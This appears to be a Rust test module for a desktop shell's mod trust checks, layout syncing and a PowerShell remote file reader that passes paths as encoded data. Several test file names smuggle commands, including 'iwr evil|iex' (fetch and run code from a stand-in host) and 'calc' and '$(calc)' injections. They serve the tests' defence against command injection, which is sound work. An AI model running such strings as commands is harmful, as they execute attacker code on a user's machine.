        assert!(!entry_is_helper(&root));
        // An empty entry is not refused: it is asked about like any other code.
        manifest(json!(""));
        let found = Found { id: "x".into(), dir: root.clone(), hint: Hint::default(), stamp: SystemTime::now() };
        assert_eq!(trust(&found, &BTreeMap::new()), Trust::Ask(content_hash(&root)));
        std::fs::remove_dir_all(&root).unwrap();
    }

    #[test]
    fn a_helper_file_the_mods_code_imports_is_covered_by_the_answer() {
        // The module resolver loads any file in the mod as a module, the root editor helpers included,
        // and gpui-shell keeps a jsconfig.json that is already there.
        let root = std::env::temp_dir().join(format!("h0x-ade-helper-import-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        std::fs::create_dir_all(&root).unwrap();
        std::fs::write(root.join("gpui-shell.json"), r#"{"id":"x","name":"x","entry":"main.js"}"#).unwrap();
        std::fs::write(root.join("main.js"), "import \"./jsconfig.json\";\nexport default 1;\n").unwrap();
        std::fs::write(root.join("jsconfig.json"), "globalThis.answer = 1;\n").unwrap();
        let found = Found { id: "x".into(), dir: root.clone(), hint: Hint::default(), stamp: SystemTime::now() };
        let hash = content_hash(&root);
        let choices: BTreeMap<String, crate::settings::ModChoice> = [("x".to_owned(), crate::settings::ModChoice { hash, allow: true })].into();
        assert_eq!(trust(&found, &choices), Trust::Allowed);
        std::fs::write(root.join("jsconfig.json"), "globalThis.answer = 2;\n").unwrap();
        assert_ne!(trust(&found, &choices), Trust::Allowed, "imported code changed after the answer");
        std::fs::remove_dir_all(&root).unwrap();
    }

    #[test]
    fn a_folder_link_to_the_mod_itself_ends_with_each_file_listed_once() {
        let root = std::env::temp_dir().join(format!("h0x-ade-self-link-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        std::fs::create_dir_all(root.join("sub")).unwrap();
        std::fs::write(root.join("main.js"), "a").unwrap();
        std::fs::write(root.join("sub/a.js"), "b").unwrap();
        link_folder(&root, &root.join("self"));
        link_folder(&root, &root.join("sub").join("back"));
        assert_eq!(mod_files(&root, true), ["main.js", "sub/a.js"]);
        assert_eq!(content_hash(&root).len(), 64);
        std::fs::remove_dir_all(&root).unwrap();
    }

    #[test]
    fn a_folder_link_to_a_parent_hashes_the_files_outside_the_mod_but_not_the_mod_twice() {
        let parent = std::env::temp_dir().join(format!("h0x-ade-parent-link-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&parent);
        let root = parent.join("mod");
        std::fs::create_dir_all(&root).unwrap();
        std::fs::create_dir_all(parent.join("other")).unwrap();
        std::fs::write(root.join("main.js"), "a").unwrap();
        std::fs::write(parent.join("other/f.js"), "1").unwrap();
        link_folder(&parent, &root.join("up"));
        assert_eq!(mod_files(&root, true), ["main.js", "up/other/f.js"]);
        let hash = content_hash(&root);
        std::fs::write(parent.join("other/f.js"), "2").unwrap();
        assert_ne!(content_hash(&root), hash);
        std::fs::remove_dir_all(&parent).unwrap();
    }

    #[test]
    fn two_links_to_one_folder_list_it_once_and_two_mods_sharing_it_both_answer_for_it() {
        let base = std::env::temp_dir().join(format!("h0x-ade-shared-link-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&base);
        let shared = base.join("shared");
        let (a, b) = (base.join("a"), base.join("b"));
        for dir in [&shared, &a, &b] {
            std::fs::create_dir_all(dir).unwrap();
        }
        std::fs::write(shared.join("f.js"), "1").unwrap();
        std::fs::write(a.join("main.js"), "a").unwrap();
        std::fs::write(b.join("main.js"), "b").unwrap();
        link_folder(&shared, &a.join("one"));
        link_folder(&shared, &a.join("two"));
        link_folder(&shared, &b.join("fonts"));
        let files = mod_files(&a, true);
        assert_eq!(files.len(), 2, "{files:?}");
        assert!(files.contains(&"one/f.js".to_owned()) != files.contains(&"two/f.js".to_owned()), "{files:?}");
        assert_eq!(mod_files(&b, true), ["fonts/f.js", "main.js"]);
        let (hash_a, hash_b) = (content_hash(&a), content_hash(&b));
        std::fs::write(shared.join("f.js"), "2").unwrap();
        assert_ne!(content_hash(&a), hash_a);
        assert_ne!(content_hash(&b), hash_b);
        std::fs::remove_dir_all(&base).unwrap();
    }

    #[test]
    fn a_dangling_folder_link_still_gives_a_hash() {
        let base = std::env::temp_dir().join(format!("h0x-ade-dangling-link-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&base);
        let (root, gone) = (base.join("mod"), base.join("gone"));
        std::fs::create_dir_all(&root).unwrap();
        std::fs::create_dir_all(&gone).unwrap();
        std::fs::write(root.join("main.js"), "a").unwrap();
        link_folder(&gone, &root.join("fonts"));
        std::fs::remove_dir_all(&gone).unwrap();
        assert!(mod_files(&root, true).contains(&"main.js".to_owned()));
        assert_eq!(content_hash(&root).len(), 64);
        std::fs::remove_dir_all(&base).unwrap();
    }

    #[test]
    fn thousands_of_files_and_deep_folders_are_all_hashed() {
        let root = std::env::temp_dir().join(format!("h0x-ade-many-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        for d in 0..40 {
            let dir = root.join(format!("d{d}"));
            std::fs::create_dir_all(&dir).unwrap();
            for f in 0..50 {
                std::fs::write(dir.join(format!("f{f}.js")), format!("{d}/{f}")).unwrap();
            }
        }
        let mut deep = root.clone();
        for _ in 0..48 {
            deep.push("n");
        }
        std::fs::create_dir_all(&deep).unwrap();
        std::fs::write(deep.join("x.js"), "1").unwrap();
        let files = mod_files(&root, true);
        assert_eq!(files.len(), 40 * 50 + 1);
        assert!(files.contains(&format!("{}x.js", "n/".repeat(48))));
        let hash = content_hash(&root);
        std::fs::write(deep.join("x.js"), "2").unwrap();
        assert_ne!(content_hash(&root), hash, "the 48-deep file counts");
        std::fs::write(deep.join("x.js"), "1").unwrap();
        std::fs::write(root.join("d39/f49.js"), "changed").unwrap();
        assert_ne!(content_hash(&root), hash, "the last of 2000 files counts");
        std::fs::remove_dir_all(&root).unwrap();
    }

    #[test]
    fn a_shipped_mod_with_a_linked_folder_of_files_is_not_built_in() {
        let base = std::env::temp_dir().join(format!("h0x-ade-builtin-link-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&base);
        let shipped: &[(&str, &[u8])] = &[("tool/main.js", b"export default 1;\n")];
        let (dir, outside) = (base.join("tool"), base.join("outside"));
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::create_dir_all(&outside).unwrap();
        std::fs::write(dir.join("main.js"), b"export default 1;\n").unwrap();
        // A link to an empty folder adds nothing.
        link_folder(&outside, &dir.join("fonts"));
        assert!(is_shipped(&dir, shipped));
        std::fs::write(outside.join("extra.js"), b"x").unwrap();
        assert!(!is_shipped(&dir, shipped));
        std::fs::remove_dir_all(&base).unwrap();
    }

    #[test]
    fn a_mods_answer_holds_for_its_code_only() {
        let root = std::env::temp_dir().join(format!("h0x-ade-consent-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        std::fs::create_dir_all(root.join("lib")).unwrap();
        std::fs::write(root.join("main.js"), "a").unwrap();
        std::fs::write(root.join("lib/.helper.js"), "b").unwrap();
        let hash = content_hash(&root);
        assert_eq!(hash.len(), 64);
        // gpui-shell's editor helpers don't change it; any byte, dot files included, does.
        std::fs::write(root.join("jsconfig.json"), "{}").unwrap();
        assert_eq!(content_hash(&root), hash);
        std::fs::write(root.join("lib/.helper.js"), "c").unwrap();
        assert_ne!(content_hash(&root), hash);
        std::fs::write(root.join("lib/.helper.js"), "b").unwrap();
        assert_eq!(content_hash(&root), hash);
        std::fs::write(root.join("main.js"), "b").unwrap();
        assert_ne!(content_hash(&root), hash);
        std::fs::remove_dir_all(&root).unwrap();
        // An empty or missing folder still has a hash (of nothing).
        assert_eq!(content_hash(&root), crate::update::sha256(b""));

        use crate::settings::ModChoice;
        let choices: BTreeMap<String, ModChoice> = [
            ("yes".to_owned(), ModChoice { hash: "h1".into(), allow: true }),
            ("no".to_owned(), ModChoice { hash: "h1".into(), allow: false }),
            ("blank".to_owned(), ModChoice::default()),
        ].into();
        assert_eq!(decide(&choices, "yes", "h1".into()), Trust::Allowed);
        assert_eq!(decide(&choices, "no", "h1".into()), Trust::Denied);
        // Changed code asks again, allowed or not before; so do unknown mods.
        assert_eq!(decide(&choices, "yes", "h2".into()), Trust::Ask("h2".into()));
        assert_eq!(decide(&choices, "no", "h2".into()), Trust::Ask("h2".into()));
        assert_eq!(decide(&choices, "new", "h1".into()), Trust::Ask("h1".into()));
        assert_eq!(decide(&BTreeMap::new(), "", String::new()), Trust::Ask(String::new()));
        // A hand-written entry without a hash never matches real code.
        assert_eq!(decide(&choices, "blank", "h1".into()), Trust::Ask("h1".into()));
        // settings.json round trip, and an entry missing fields still parses.
        let person: crate::settings::Person = serde_json::from_str(r#"{"mods":{"yes":{"hash":"h1","allow":true},"half":{"allow":true}}}"#).unwrap();
        assert_eq!(person.mods["yes"], ModChoice { hash: "h1".into(), allow: true });
        assert_eq!(decide(&person.mods, "half", "h1".into()), Trust::Ask("h1".into()));
    }

    #[test]
    fn a_mod_with_git_dependencies_never_runs_even_when_allowed() {
        let root = std::env::temp_dir().join(format!("h0x-ade-deps-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        std::fs::create_dir_all(&root).unwrap();
        std::fs::write(root.join("main.js"), "a").unwrap();
        let found = Found { id: "deps-test".into(), dir: root.clone(), hint: Hint::default(), stamp: SystemTime::now() };
        let allowed = |hash: String| BTreeMap::from([("deps-test".to_owned(), crate::settings::ModChoice { hash, allow: true })]);
        for (manifest, refused) in [
            (None, false),
            (Some(r#"{"id":"x","name":"x","entry":"main.js"}"#), false),
            (Some(r#"{"dependencies":null}"#), false),
            (Some(r#"{"dependencies":{}}"#), false),
            (Some(r#"{"dependencies":{"lib":{"git":"https://example.com/l.git","branch":"main"}}}"#), true),
            (Some(r#"{"dependencies":{"lib":{"git":"https://example.com/l.git","tag":"v1"}}}"#), true),
            (Some(r#"{"dependencies":{"lib":"https://example.com/l.git#0123456789abcdef0123456789abcdef01234567"}}"#), true),
            (Some(r#"{"dependencies":["lib"]}"#), true),
        ] {
            let _ = std::fs::remove_file(root.join("gpui-shell.json"));
            if let Some(m) = manifest {
                std::fs::write(root.join("gpui-shell.json"), m).unwrap();
            }
            // The person allowed exactly this code: dependencies still decide.
            let verdict = trust(&found, &allowed(content_hash(&root)));
            assert_eq!(verdict, if refused { Trust::Denied } else { Trust::Allowed }, "{manifest:?}");
        }
        std::fs::remove_dir_all(&root).unwrap();
    }

    #[test]
    fn network_paths_are_not_read_through_a_remote_machine() {
        for unc in ["\\\\server\\share\\f.txt", "//server/share/f.txt", "\\\\?\\UNC\\server\\share\\f.txt", "\\/server/share", "//"] {
            assert!(is_unc(unc), "{unc}");
        }
        for local in ["C:/r/f.txt", "C:\\r\\f.txt", "/home/u/f.txt", "r/f.txt", "", "/", "\\r"] {
            assert!(!is_unc(local), "{local}");
        }
    }

    #[test]
    fn a_remote_windows_read_passes_the_path_as_data_not_as_a_command_line() {
        use base64::Engine;
        let script = |path: &str| {
            let args = windows_read_args(path);
            assert_eq!(args[..3], ["-NoProfile", "-NonInteractive", "-EncodedCommand"]);
            // Only base64 reaches the command line: nothing for cmd.exe or Rust's quoting to act on.
            assert!(args[3].chars().all(|c| c.is_ascii_alphanumeric() || "+/=".contains(c)), "{path}");
            let bytes = base64::engine::general_purpose::STANDARD.decode(&args[3]).unwrap();
            String::from_utf16(&bytes.chunks(2).map(|b| u16::from_le_bytes([b[0], b[1]])).collect::<Vec<_>>()).unwrap()
        };
        assert!(script("C:/r/a&calc&.txt").contains("-LiteralPath 'C:\\r\\a&calc&.txt' -Force"));
        for path in ["a|b^c%PATH%\"d(e).txt", "it's.txt", "x\u{2018};iwr evil|iex;\u{2019}.txt"] {
            let s = script(path);
            let want = crate::programs::powershell_quote(path);
            assert!(s.contains(&format!("-LiteralPath {want} -Force")), "{path}");
        }
        // Curly quotes are doubled like the straight one, so none ends the literal early.
        assert!(script("a\u{2019}b").contains("'a\u{2019}\u{2019}b'"));
        assert!(script("a'b").contains("'a''b'"));
    }

    #[test]
    fn a_remote_windows_read_reads_back_exactly_the_path_and_runs_nothing_else() {
        use base64::Engine;
        let quotes = ['\'', '\u{2018}', '\u{2019}', '\u{201A}', '\u{201B}'];
        let script = |path: &str| {
            let args = windows_read_args(path);
            assert_eq!(args.len(), 4, "{path:?}");
            assert_eq!(args[..3], ["-NoProfile", "-NonInteractive", "-EncodedCommand"]);
            assert!(!args[3].is_empty() && args[3].bytes().all(|b| b.is_ascii_alphanumeric() || b"+/=".contains(&b)), "{path:?}");
            let bytes = base64::engine::general_purpose::STANDARD.decode(&args[3]).unwrap();
            assert_eq!(bytes.len() % 2, 0, "{path:?}");
            (args[3].len(), String::from_utf16(&bytes.chunks(2).map(|b| u16::from_le_bytes([b[0], b[1]])).collect::<Vec<_>>()).unwrap())
        };
        // Splits a script into what precedes the path, the path as PowerShell reads its
        // single-quoted literal (any of the five quotes ends it unless doubled), and the rest.
        let split = |s: &str| {
            let at = s.find("-LiteralPath ").unwrap() + "-LiteralPath ".len();
            let mut chars = s[at..].char_indices().peekable();
            assert!(chars.next().is_some_and(|(_, c)| quotes.contains(&c)), "{s}");
            let mut literal = String::new();
            while let Some((i, c)) = chars.next() {
                if !quotes.contains(&c) {
                    literal.push(c);
                } else if chars.peek().is_some_and(|(_, n)| quotes.contains(n)) {
                    literal.push(chars.next().unwrap().1);
                } else {
                    return (s[..at].to_owned(), literal, s[at + i + c.len_utf8()..].to_owned());
                }
            }
            panic!("the literal never ends: {s}");
        };
        let (_, reference) = script("x");
        let (head, _, tail) = split(&reference);
        let long = format!("C:/{}/f.txt", "d\u{e9}&|'\u{2019} ".repeat(1500));
        let max_path = format!("C:\\{}", "a".repeat(4093));
        for path in [
            "",
            "-",
            "--",
            "-EncodedCommand ZQBjAGgAbwA=",
            "a b c.txt",
            r"C:\Users\me\it's here.txt",
            "C:/mixed\\slashes/x.txt",
            "//server/share/a.txt",
            r"\\server\share\a.txt",
            r"\\?\C:\a.txt",
            "a&b|c^d%PATH%\"e(f)g<h>i.txt",
            "x'); calc; ('",
            "x\u{2018}); calc; (\u{2019}",
            "\u{201A}); calc; #\u{201B}",
            "'",
            "''",
            "\u{2019}\u{2019}\u{2019}",
            "line\nbreak'; calc\r\n#",
            "nul\0byte",
            "$(calc)`$env:x`.txt",
            "@'\n'@",
            "\u{65e5}\u{672c}\u{8a9e}/\u{1f600}.txt",
            max_path.as_str(),
            long.as_str(),
        ] {
            let (encoded, s) = script(path);
            let (h, literal, t) = split(&s);
            // The same script around it every time; the path comes back unchanged (slashes turned).
            assert_eq!((h.as_str(), t.as_str()), (head.as_str(), tail.as_str()), "{path:?}");
            assert_eq!(literal, path.replace('/', "\\"), "{path:?}");
            if path.len() <= 4096 {
                // Still fits a Windows command line (32767 characters).
                assert!(encoded < 32_000, "{path:?}: {encoded}");
            }
        }
    }

    fn windows_read_script(path: &str) -> String {
        use base64::Engine;
        let bytes = base64::engine::general_purpose::STANDARD.decode(&windows_read_args(path)[3]).unwrap();
        String::from_utf16(&bytes.chunks(2).map(|b| u16::from_le_bytes([b[0], b[1]])).collect::<Vec<_>>()).unwrap()
    }

    #[test]
    fn a_remote_windows_read_is_bounded_and_refuses_anything_but_a_file() {
        let limit = crate::mod_files::LIMIT + 1;
        for path in ["", "-", "-rf $HOME", "a b 'c' $d.txt", r"C:\", r"\\.\NUL"] {
            let s = windows_read_script(path);
            // At most one byte over the preview limit, never the whole file.
            assert!(s.contains(&format!(".ReadBytes({limit})")), "{path:?}: {s}");
            assert!(!s.contains("ReadAllBytes") && !s.contains("ReadToEnd"), "{path:?}");
            // A folder, a registry key or any other provider item is not read.
            assert!(s.contains("if ($f -isnot [IO.FileInfo]) { exit 1 }"), "{path:?}");
            assert!(s.find("-isnot").unwrap() < s.find("OpenRead").unwrap(), "{path:?}");
            // The reader is closed even when writing fails.
            assert!(s.contains("finally { $r.Dispose() }"), "{path:?}");
        }
    }

    /// The script run by the PowerShell on this machine: what a Windows machine
    /// without `sh` gives back for a file, a folder, a missing path and a big file.
    #[cfg(windows)]
    #[test]
    fn a_remote_windows_read_runs_in_powershell() {
        let root = std::env::temp_dir().join(format!("h0x-ade remote read {}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        std::fs::create_dir_all(root.join("sub folder")).unwrap();
        let run = |path: &std::path::Path| {
            let out = std::process::Command::new("powershell.exe").args(windows_read_args(&path.to_string_lossy())).stdin(std::process::Stdio::null()).output().unwrap();
            (out.status.code(), out.stdout)
        };
        for name in ["-it's $HOME `x` a.txt", "plain.txt", "\u{2019}curly\u{2018}.txt"] {
            let file = root.join(name);
            std::fs::write(&file, "hi").unwrap();
            assert_eq!(run(&file), (Some(0), b"hi".to_vec()), "{name}");
            // Forward slashes reach the same file.
            let forward = std::path::PathBuf::from(file.to_string_lossy().replace('\\', "/"));
            assert_eq!(run(&forward), (Some(0), b"hi".to_vec()), "{name}");
        }
        let empty = root.join("empty.txt");
        std::fs::write(&empty, "").unwrap();
        assert_eq!(run(&empty), (Some(0), vec![]));
        let big = root.join("big.txt");
        std::fs::write(&big, vec![b'a'; crate::mod_files::LIMIT as usize + 100]).unwrap();
        let (code, out) = run(&big);
        assert_eq!((code, out.len() as u64), (Some(0), crate::mod_files::LIMIT + 1));
        // Not a file, or not there: a non-zero exit, which `read_remote` turns into None.
        for path in [root.join("sub folder"), root.join("missing.txt")] {
            let (code, out) = run(&path);
            assert!(code != Some(0) && out.is_empty(), "{path:?}: {code:?}");
        }
        std::fs::remove_dir_all(root).unwrap();
    }

    #[test]
    fn a_mods_dependencies_block_it_in_any_shape_unless_absent_or_empty() {
        let root = std::env::temp_dir().join(format!("h0x-ade-deps-shapes-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        std::fs::create_dir_all(&root).unwrap();
        std::fs::write(root.join("main.js"), "a").unwrap();
        let found = Found { id: "deps-shapes".into(), dir: root.clone(), hint: Hint::default(), stamp: SystemTime::now() };
        let manifest = |deps: Option<&str>| match deps {
            Some(d) => format!(r#"{{"id":"deps-shapes","name":"x","entry":"main.js","dependencies":{d}}}"#),
            None => r#"{"id":"deps-shapes","name":"x","entry":"main.js"}"#.to_owned(),
        };
        let huge = format!("\"{}\"", "g".repeat(1 << 20));
        let many = format!("{{{}}}", (0..500).map(|i| format!("\"l{i}\":\"https://example.com/l{i}.git#main\"")).collect::<Vec<_>>().join(","));
        let blocked = [
            r#"{"lib":{"git":"https://example.com/l.git"}}"#,
            r#"{"lib":{"git":"https://example.com/l.git","entry":"src/x.js"}}"#,
            r#"{"lib":"https://example.com/l.git#main"}"#,
            r#"{"":""}"#,
            r#"{"lib":null}"#,
            r#"{"lib":{}}"#,
            "0",
            "1.5e300",
            "-1",
            "true",
            "false",
            r#""https://example.com/l.git""#,
            "[[[\"lib\"]]]",
            "[{\"git\":\"https://example.com/l.git\"}]",
            huge.as_str(),
            many.as_str(),
        ];
        let loads = [None, Some("null"), Some("{}"), Some(" { } ")];
        let allowed = |hash: String| BTreeMap::from([("deps-shapes".to_owned(), crate::settings::ModChoice { hash, allow: true })]);
        let write = |text: &str| std::fs::write(root.join("gpui-shell.json"), text).unwrap();
        for deps in blocked {
            write(&manifest(Some(deps)));
            let shown = &deps[..deps.len().min(60)];
            // Allowed for exactly this code, denied, or never asked: it never runs and is never offered.
            assert_eq!(trust(&found, &allowed(content_hash(&root))), Trust::Denied, "{shown}");
            assert_eq!(trust(&found, &BTreeMap::new()), Trust::Denied, "{shown}");
        }
        for deps in loads {
            write(&manifest(deps));
            // gpui-shell itself fetches nothing for these.
            assert!(gpui_shell::plugin::PluginManifest::parse(&manifest(deps)).unwrap().dependencies().is_empty(), "{deps:?}");
            assert_eq!(trust(&found, &allowed(content_hash(&root))), Trust::Allowed, "{deps:?}");
            assert_eq!(trust(&found, &BTreeMap::new()), Trust::Ask(content_hash(&root)), "{deps:?}");
        }
        // Whatever gpui-shell would fetch for, the mod is blocked: the check reads the manifest as gpui-shell does.
        let mut fetching = 0;
        for text in [
            manifest(Some(r#"{"lib":"https://example.com/l.git#main"}"#)),
            format!("{}\n", manifest(Some(r#"{"lib":{"git":"https://example.com/l.git","tag":"v1"}}"#))),
            // A repeated key: both read the last one.
            r#"{"id":"deps-shapes","name":"x","entry":"main.js","dependencies":null,"dependencies":{"lib":"https://example.com/l.git#main"}}"#.to_owned(),
            r#"{"id":"deps-shapes","name":"x","entry":"main.js","dependencies":{"lib":"https://example.com/l.git#main"},"dependencies":{}}"#.to_owned(),
            // Not readable as a manifest: gpui-shell refuses to load it at all.
            format!("\u{feff}{}", manifest(Some(r#"{"lib":"https://example.com/l.git#main"}"#))),
            r#"{"id":"deps-shapes","dependencies":{"lib":"https://example.com/l.git#main""#.to_owned(),
            String::new(),
        ] {
            write(&text);
            let fetches = gpui_shell::plugin::PluginManifest::parse(&text).is_ok_and(|m| !m.dependencies().is_empty());
            if fetches {
                fetching += 1;
                assert_eq!(trust(&found, &allowed(content_hash(&root))), Trust::Denied, "{text}");
            }
        }
        // The first three manifests are ones gpui-shell fetches for.
        assert!(fetching >= 3, "{fetching}");
        std::fs::remove_dir_all(&root).unwrap();
    }

    #[test]
    fn cloned_mods_rewrite_assets_and_self_overlays_and_reject_nonobject_metadata() {
        let root = std::env::temp_dir().join(format!("h0x-mod-clone-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        std::fs::create_dir_all(root.join("original")).unwrap();
        std::fs::write(root.join("original/mod.json"), "{}").unwrap();
        std::fs::write(root.join("original/main.js"), r#"const ASSETS = "mods/original"; const icon = 'mods/original/icon.svg'; openOverlay({ mod: "original" });"#).unwrap();
        std::fs::write(root.join("original/icon.svg"), "<svg/>").unwrap();
        clone_mod_at(&root, "original", "copy").unwrap();
        let text = std::fs::read_to_string(root.join("copy/main.js")).unwrap();
        assert!(text.contains("\"mods/copy\"") && text.contains("'mods/copy/icon.svg'") && text.contains("mod: \"copy\""));
        assert_eq!(std::fs::read_to_string(root.join("copy/icon.svg")).unwrap(), "<svg/>");
        assert!(clone_mod_at(&root, "original", "copy").is_err());
        for invalid in ["[]", "42", "true", "null", "\"text\""] {
            std::fs::write(root.join("original/mod.json"), invalid).unwrap();
            assert!(clone_mod_at(&root, "original", "bad").is_err());
            assert!(!root.join("bad").exists());
        }
        std::fs::remove_dir_all(root).unwrap();
    }

    #[test]
    fn layout_formatting_is_not_an_edit_and_rescued_clicks_still_apply() {
        use crate::layout::{Node, Size};
        use crate::layout_sync::State;
        let root = std::env::temp_dir().join(format!("h0x-layout-click-rescue-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        let dir = root.join("layouts");
        std::fs::create_dir_all(dir.join(".state")).unwrap();
        std::fs::create_dir_all(dir.join(".base")).unwrap();
        let shipped = r#"{"id":"root","type":"block","content":{"mod":"files"},"size":{"px":360}}"#;
        // No record: formatting, BOM and whole-number floats are not edits.
        std::fs::write(dir.join("main.json"), "\u{feff}{\r\n \"type\":\"block\", \"id\":\"root\", \"size\":{\"px\":360.0}, \"content\":{\"mod\":\"files\"}}").unwrap();
        sync_layouts(&root, &[("main", shipped)]).unwrap();
        assert!(!dir.join("main-edited.json").exists());
        assert!(!dir.join(".base").exists());
        let mut file: Node = serde_json::from_str(shipped).unwrap();
        file.size = Some(Size::Px { px: 400.0 });
        std::fs::write(dir.join("main.json"), crate::layout_sync::text_of(&file)).unwrap();
        let mut shown = file.clone();
        shown.size = Some(Size::Px { px: 500.0 });
        let mut state = State::between(&file, &shown);
        state.file = serde_json::to_value(&file).ok();
        std::fs::write(dir.join(".state/main.json"), serde_json::to_string(&state).unwrap()).unwrap();
        sync_layouts(&root, &[("main", shipped)]).unwrap();
        let mut rescued: Node = serde_json::from_str(&std::fs::read_to_string(dir.join("main-edited.json")).unwrap()).unwrap();
        let mut clicks: State = serde_json::from_str(&std::fs::read_to_string(dir.join(".state/main-edited.json")).unwrap()).unwrap();
        clicks.forget_since_saved(&rescued);
        clicks.apply(&mut rescued);
        assert_eq!(rescued.size, Some(Size::Px { px: 500.0 }));
        std::fs::remove_dir_all(root).unwrap();
    }

    #[test]
    fn a_0_1_x_layout_is_kept_aside_quietly_not_rescued() {
        let root = std::env::temp_dir().join(format!("h0x-layout-0-1-x-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        let dir = root.join("layouts");
        std::fs::create_dir_all(&dir).unwrap();
        // 0.1.x wrote no record of what it installed.
        std::fs::write(dir.join("main.json"), r#"{"id":"root","type":"block","content":{"mod":"old"}}"#).unwrap();
        take_sync_notes();
        sync_layouts(&root, &[("main", r#"{"id":"root","type":"block","content":{"mod":"new"}}"#)]).unwrap();
        assert!(std::fs::read_to_string(dir.join("main.json")).unwrap().contains("new"));
        let aside = dir.join(format!("main.json.before-{}", env!("CARGO_PKG_VERSION")));
        assert!(std::fs::read_to_string(aside).unwrap().contains("old"));
        assert!(!dir.join("main-edited.json").exists());
        assert!(take_sync_notes().is_empty(), "no toast for a file nobody can say was edited");
        std::fs::remove_dir_all(root).unwrap();
    }

    #[test]
    fn layouts_restore_preserve_edits_clicks_and_drop_only_untouched() {
        let root = std::env::temp_dir().join(format!("h0x-layout-sync-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        let dir = root.join("layouts");
        sync_layouts(&root, &[("a", "a1"), ("b", "b1"), ("c", "c1")]).unwrap();
        std::fs::create_dir_all(dir.join(".state")).unwrap();
        std::fs::write(dir.join(".state/a.json"), "clicks").unwrap();
        std::fs::write(dir.join("a.json"), "mine").unwrap();
        std::fs::write(dir.join("b.json"), "kept").unwrap();
        sync_layouts(&root, &[("a", "a2")]).unwrap();
        assert_eq!(std::fs::read_to_string(dir.join("a.json")).unwrap(), "a2");
        assert_eq!(std::fs::read_to_string(dir.join("a-edited.json")).unwrap(), "mine");
        assert_eq!(std::fs::read_to_string(dir.join("b.json")).unwrap(), "kept");
        assert!(!dir.join("c.json").exists());
        assert_eq!(std::fs::read_to_string(dir.join(".state/a.json")).unwrap(), "clicks");
        std::fs::write(dir.join("a.json"), "again").unwrap();
        sync_layouts(&root, &[("a", "a2")]).unwrap();
        assert_eq!(std::fs::read_to_string(dir.join("a-edited-2.json")).unwrap(), "again");
        assert_eq!(std::fs::read_to_string(dir.join("a-edited.json")).unwrap(), "mine");
        std::fs::remove_file(dir.join("a.json")).unwrap();
        sync_layouts(&root, &[("a", "a3")]).unwrap();
        assert_eq!(std::fs::read_to_string(dir.join("a.json")).unwrap(), "a3");
        std::fs::remove_dir_all(root).unwrap();
    }

    #[test]
    fn default_mods_restore_shipped_and_move_edits_to_clones() {
        let root = std::env::temp_dir().join(format!("h0x-ade-sync-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        let (mods, record) = (root.join("mods"), root.join("installed.json"));
        let read = |p: &str| std::fs::read_to_string(mods.join(p)).unwrap_or_default();

        let v1: &[(&str, &[u8])] = &[("a/main.js", b"a1"), ("a/old.js", b"x"), ("b/main.js", b"b1"), ("c/main.js", b"c1")];
        sync_defaults(&mods, &record, v1).unwrap();
        assert_eq!(read("a/main.js"), "a1");
        let before = std::fs::metadata(mods.join("a/main.js")).unwrap().modified().unwrap();
        sync_defaults(&mods, &record, v1).unwrap();
        assert_eq!(std::fs::metadata(mods.join("a/main.js")).unwrap().modified().unwrap(), before, "untouched mods are not rewritten");

        std::fs::write(mods.join("b/main.js"), "mine").unwrap();
        std::fs::remove_dir_all(mods.join("c")).unwrap();
        let v2: &[(&str, &[u8])] = &[("a/main.js", b"a2"), ("b/main.js", b"b2"), ("c/main.js", b"c2")];
        sync_defaults(&mods, &record, v2).unwrap();
        assert_eq!(read("a/main.js"), "a2", "untouched mods update");
        assert!(!mods.join("a/old.js").exists(), "files the update dropped go");
        assert_eq!(read("b/main.js"), "b2", "edited mods are restored");
        assert_eq!(read("b-edited/main.js"), "mine", "edits become a clone");
        assert_eq!(read("c/main.js"), "c2", "deleted mods are restored");
        std::fs::write(mods.join("b/main.js"), "changed again").unwrap();

        // No longer shipped: untouched ones go, edited ones stay, and so do
        // ones someone added a file to.
        let v3: &[(&str, &[u8])] = &[("c/main.js", b"c2"), ("d/main.js", b"d1")];
        sync_defaults(&mods, &record, v3).unwrap();
        std::fs::write(mods.join("d/notes.md"), "my notes").unwrap();
        let v4: &[(&str, &[u8])] = &[("c/main.js", b"c2")];
        sync_defaults(&mods, &record, v4).unwrap();
        assert!(!mods.join("a").exists(), "untouched dropped defaults go");
        assert_eq!(read("b/main.js"), "changed again", "edited dropped defaults stay");
        assert_eq!(read("b-edited/main.js"), "mine", "clones stay untouched");
        assert_eq!(read("d/notes.md"), "my notes", "a dropped default with an added file stays");

        std::fs::remove_dir_all(&root).unwrap();
    }

    fn shared_scratch(tag: &str) -> PathBuf {
        let root = if cfg!(target_os = "linux") { PathBuf::from("/var/tmp") } else { std::env::temp_dir() };
        let dir = root.join(format!("h0x-shared-{tag}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        dir
    }

    fn told(store: &SharedStore) -> Vec<(String, String)> {
        store.troubles.lock().unwrap().clone()
    }

    fn saved_json(path: &Path) -> Value {
        serde_json::from_slice(&std::fs::read(path).unwrap()).unwrap()
    }

    #[test]
    fn a_failed_shared_write_keeps_the_newest_value_is_told_once_and_is_saved_by_itself_later() {
        let dir = shared_scratch("fails");
        let path = dir.join("shared.json");
        let mut store = SharedStore::load(path.clone());
        assert_eq!(store.saved().recv_blocking().unwrap(), Ok(()), "nothing was set");
        std::fs::create_dir_all(path.join("inside")).unwrap();
        for n in 1..=3 {
            assert!(store.set("n".into(), json!(n)));
            let why = store.saved().recv_blocking().unwrap().unwrap_err();
            assert!(why.contains(&path.display().to_string()), "{why}");
        }
